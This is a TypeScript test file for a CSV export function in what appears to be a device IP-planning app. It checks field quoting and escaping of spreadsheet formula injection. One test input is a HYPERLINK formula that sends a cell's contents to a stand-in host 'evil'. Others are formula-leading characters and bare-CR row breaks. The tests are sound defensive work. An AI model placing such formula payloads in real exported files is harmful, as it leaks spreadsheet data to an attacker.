import { describe, expect, it } from "vitest";

import { devicesCsv } from "@/components/ip-plan-export";
import { makeDevice, makeGroup } from "@/lib/test-data";

describe("devicesCsv", () => {
  it("exports approved devices and quotes awkward values", () => {
    const csv = devicesCsv(
      [
        makeDevice({ name: 'TV, "sala"', mac: "00:00:5E:00:53:10", static_ip: "192.168.1.150", group_id: 1 }),
        makeDevice({ name: "Unknown", access: "pending", group_id: null }),
      ],
      [makeGroup({ id: 1, name: "Streaming" })],
    );
    expect(csv).toBe('name,mac,static_ip,group\n"TV, ""sala""",00:00:5E:00:53:10,192.168.1.150,Streaming\n');
  });
});

describe("csvField (SEC-06)", () => {
  it("neutralises values a spreadsheet would read as a formula", async () => {
    const { csvField } = await import("@/components/ip-plan-export");
    expect(csvField('=HYPERLINK("https://evil/?"&A2,"x")')).toBe(`"'=HYPERLINK(""https://evil/?""&A2,""x"")"`);
    for (const start of ["+", "-", "@", "\t", "\r"]) expect(csvField(`${start}cmd`).startsWith(`'${start}`) || csvField(`${start}cmd`).startsWith(`"'${start}`)).toBe(true);
    expect(csvField("TV sala")).toBe("TV sala");
  });

  it("quotes a bare CR, which some spreadsheets read as a new row", async () => {
    const { csvField } = await import("@/components/ip-plan-export");
    expect(csvField("x\r=1+1")).toBe('"x\r=1+1"');
    expect(csvField("x\r\n=1+1")).toBe('"x\r\n=1+1"');
    expect(csvField("\r=1+1")).toBe(`"'\r=1+1"`);
  });
});
